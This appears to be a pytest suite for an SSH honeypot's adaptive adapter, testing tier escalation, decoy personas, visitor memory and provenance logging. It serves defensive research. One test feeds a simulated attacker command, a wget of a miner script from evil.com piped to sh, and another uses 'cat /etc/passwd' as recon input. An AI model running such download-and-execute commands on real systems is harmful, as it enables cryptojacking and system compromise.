"""
Tests for Sensor Production Adaptive Adapter (sensor/adaptive_server.py).
Pre-registered in SPEC.md Section 5.1, Section 5.3 and Spike S1.
"""

from __future__ import annotations

import os
import tempfile
import pytest
from gatekeeper.decision_api import DecisionEngine
from gatekeeper.visitor_memory import VisitorMemory
from sensor.adaptive_server import PersonaManager, AdaptiveSessionAdapter


def test_persona_manager_identity_coherence():
    """Verify that all personas share the unified system identity (SPEC Risk R8)."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        pm = PersonaManager(base_dir=tmp_dir)
        p1 = pm.get_persona("T1")
        p2 = pm.get_persona("T2")

        # Distro and kernel must be strictly identical across tiers
        assert p1.distro == p2.distro == "Debian"
        assert p1.hostname == p2.hostname
        assert p1.kernel_release == p2.kernel_release

        # Filesystem overlay differences: T2 has richer decoy files
        assert os.path.exists(os.path.join(p2.fs_dir, "etc", "motd"))
        assert os.path.exists(os.path.join(p2.fs_dir, "var", "www"))
        assert not os.path.exists(os.path.join(p1.fs_dir, "var", "www"))


def test_adaptive_session_escalation_flow():
    """Test full session lifecycle with upward-only tier escalation."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        db_path = os.path.join(tmp_dir, "test_decisions.db")
        memory = VisitorMemory(db_path=db_path)
        engine = DecisionEngine(memory=memory, salt="test_salt")
        # This test isolates tier callbacks; durable default admission has its own tests.
        engine.policy.max_escalation_fraction = 1.0
        pm = PersonaManager(base_dir=tmp_dir)

        adapter = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.22",
            session_id="sess_001",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LAB",
        )

        # Starts at T1
        assert adapter.current_tier == "T1"
        assert adapter.get_active_persona().tier == "T1"

        # Connection stage (S1)
        adapter.on_kex_completed(client_version="SSH-2.0-paramiko_2.8.0", hassh="abcdef123456")
        assert adapter.current_tier == "T1"

        # Auth stage (S2) with high failed attempts -> triggers escalation
        adapter.on_auth_completed(success=True, failed_count=10, username="root")
        
        # After command invocation with high value signal
        adapter.on_command_received("wget http://evil.com/miner.sh; sh miner.sh")
        # System escalated to T2 or T3
        assert adapter.current_tier in ("T2", "T3")
        # Persona reflects escalated tier
        assert adapter.get_active_persona().tier == adapter.current_tier


def test_adaptive_session_monotone_upward_invariant():
    """Verify that once escalated to T2, the session never downgrades to T1."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        memory = VisitorMemory(db_path=os.path.join(tmp_dir, "mem.db"))
        engine = DecisionEngine(memory=memory)
        pm = PersonaManager(base_dir=tmp_dir)

        adapter = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.33",
            session_id="sess_002",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LAB",
        )

        # Manually force escalation to T2
        adapter.escalate_to("T2")
        assert adapter.current_tier == "T2"

        # Attempt to escalate to T1 (downgrade)
        adapter.escalate_to("T1")
        # Invariant preserved: remains T2
        assert adapter.current_tier == "T2"


def test_adaptive_session_fail_cheap_guarantee():
    """Verify fail-cheap: if decision engine errors, session continues safely in T1."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        pm = PersonaManager(base_dir=tmp_dir)

        class BrokenEngine:
            def decide(self, *args, **kwargs):
                raise RuntimeError("Database connection crashed")

        adapter = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.44",
            session_id="sess_003",
            decision_engine=BrokenEngine(),
            persona_manager=pm,
            provenance="LAB",
        )

        # Triggers decision with broken engine
        adapter.on_command_received("ls -la")
        # Remains in safe default tier T1 without raising exception
        assert adapter.current_tier == "T1"


def test_adaptive_session_full_lifecycle_visitor_memory_persistence():
    """Verify that ending an SSH session through the adapter records history in visitor memory."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        db_path = os.path.join(tmp_dir, "test_lifecycle.db")
        engine = DecisionEngine(db_path=db_path, salt="test_lifecycle_salt")
        engine.policy.max_escalation_fraction = 1.0  # Isolate lifecycle persistence.
        pm = PersonaManager(base_dir=tmp_dir)
        ip = "198.51.100.77"

        # Session 1: Client connects, authenticates, runs commands, and disconnects
        adapter1 = AdaptiveSessionAdapter(
            visitor_ip=ip,
            session_id="sess_lifecycle_01",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LAB",
        )
        adapter1.on_kex_completed(client_version="SSH-2.0-OpenSSH_8.9", hassh="12345")
        adapter1.on_auth_completed(success=True, failed_count=5, username="root")
        assert adapter1.current_tier == "T2"

        adapter1.on_command_received("uname -a")
        adapter1.on_command_received("id")
        adapter1.on_command_received("cat /etc/passwd")

        # Disconnect triggers session persistence
        adapter1.on_session_closed()

        # Verify visitor memory in SQLite
        profile = engine.memory.get_visitor(ip)
        assert profile is not None
        assert profile["n_sessions"] == 1
        assert profile["highest_tier_served"] == "T2"

        # Session 2 from same IP: Adapter recognizes returning visitor
        adapter2 = AdaptiveSessionAdapter(
            visitor_ip=ip,
            session_id="sess_lifecycle_02",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LAB",
        )
        assert adapter2.visitor_ip == ip
        # Memory lookup in decide recognizes returning visitor
        d2 = engine.decide(session_id="sess_lifecycle_02", source_ip=ip, stage="S1")
        assert d2["fail_cheap"] is False


def test_adaptive_session_tier_changed_callback():
    """Verify that tier escalation fires on_tier_changed callback with updated persona."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        pm = PersonaManager(base_dir=tmp_dir)
        escalations = []

        def callback(new_tier, new_persona):
            escalations.append((new_tier, new_persona.hostname))

        adapter = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.88",
            session_id="sess_callback_01",
            decision_engine=None,
            persona_manager=pm,
            on_tier_changed=callback,
            provenance="LAB",
        )

        assert adapter.current_tier == "T1"
        assert len(escalations) == 0

        # Escalate to T2
        success = adapter.escalate_to("T2")
        assert success is True
        assert len(escalations) == 1
        assert escalations[0][0] == "T2"


def test_adaptive_session_requires_explicit_provenance():
    """Verify AdaptiveSessionAdapter requires explicit provenance and writes it to decision log."""
    import sqlite3
    with tempfile.TemporaryDirectory() as tmp_dir:
        db_path = os.path.join(tmp_dir, "sensor_prov.db")
        memory = VisitorMemory(db_path=db_path)
        engine = DecisionEngine(db_path=db_path, memory=memory)
        pm = PersonaManager(base_dir=tmp_dir)

        # 1. Omitting provenance parameter raises TypeError
        with pytest.raises(TypeError, match="provenance"):
            AdaptiveSessionAdapter(  # type: ignore[call-arg]
                visitor_ip="198.51.100.98",
                session_id="sess_missing_prov",
                decision_engine=engine,
                persona_manager=pm,
            )

        # 2. Invalid provenance raises ValueError
        with pytest.raises(ValueError, match="Invalid provenance"):
            AdaptiveSessionAdapter(
                visitor_ip="198.51.100.98",
                session_id="sess_bad_prov",
                decision_engine=engine,
                persona_manager=pm,
                provenance="INVALID_TAG",
            )

        # 3. Explicit LAB provenance (default lab launcher) writes LAB to SQLite
        adapter_lab = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.99",
            session_id="sess_lab_sensor_01",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LAB",
        )
        assert adapter_lab.provenance == "LAB"
        adapter_lab.on_kex_completed(client_version="SSH-2.0-OpenSSH_8.9", hassh="test_hassh")

        conn = sqlite3.connect(db_path)
        row = conn.execute("SELECT provenance FROM decision_log WHERE session_id = 'sess_lab_sensor_01'").fetchone()
        conn.close()
        assert row is not None
        assert row[0] == "LAB"

        # 4. Explicit LIVE provenance (reserved for gated VPS trial) writes LIVE to SQLite
        adapter_live = AdaptiveSessionAdapter(
            visitor_ip="198.51.100.100",
            session_id="sess_live_vps_01",
            decision_engine=engine,
            persona_manager=pm,
            provenance="LIVE",
        )
        assert adapter_live.provenance == "LIVE"
        adapter_live.on_kex_completed(client_version="SSH-2.0-OpenSSH_8.9", hassh="test_hassh")

        conn = sqlite3.connect(db_path)
        row_live = conn.execute("SELECT provenance FROM decision_log WHERE session_id = 'sess_live_vps_01'").fetchone()
        conn.close()
        assert row_live is not None
        assert row_live[0] == "LIVE"



def test_unreachable_gatekeeper_preserves_existing_and_new_tiers(tmp_path, monkeypatch):
    import socket
    from unittest.mock import Mock
    from gatekeeper.decision_api import GatekeeperClient

    monkeypatch.setenv("NO_PROXY", "127.0.0.1")
    # Reserve a loopback port without listening, so no other process can answer.
    with socket.socket() as offline:
        offline.bind(("127.0.0.1", 0))
        url = f"http://127.0.0.1:{offline.getsockname()[1]}"
        client = GatekeeperClient(url, timeout=.2)
        personas = PersonaManager(base_dir=tmp_path)
        for tier in ("T2", "T1"):
            observed = []

            def decide(**kwargs):
                response = client.decide(**kwargs)
                observed.append(response)
                return response

            adapter = AdaptiveSessionAdapter("127.0.0.1", tier, Mock(decide=decide),
                                             personas, provenance="LAB")
            adapter.escalate_to(tier)
            for command in ("id", "uname -a", "ls /opt/deploy"):
                adapter.on_command_received(command)
                assert adapter.current_tier == tier
            assert len(observed) == 3
            assert all(row["fail_cheap"] and row["tier"] == tier for row in observed)
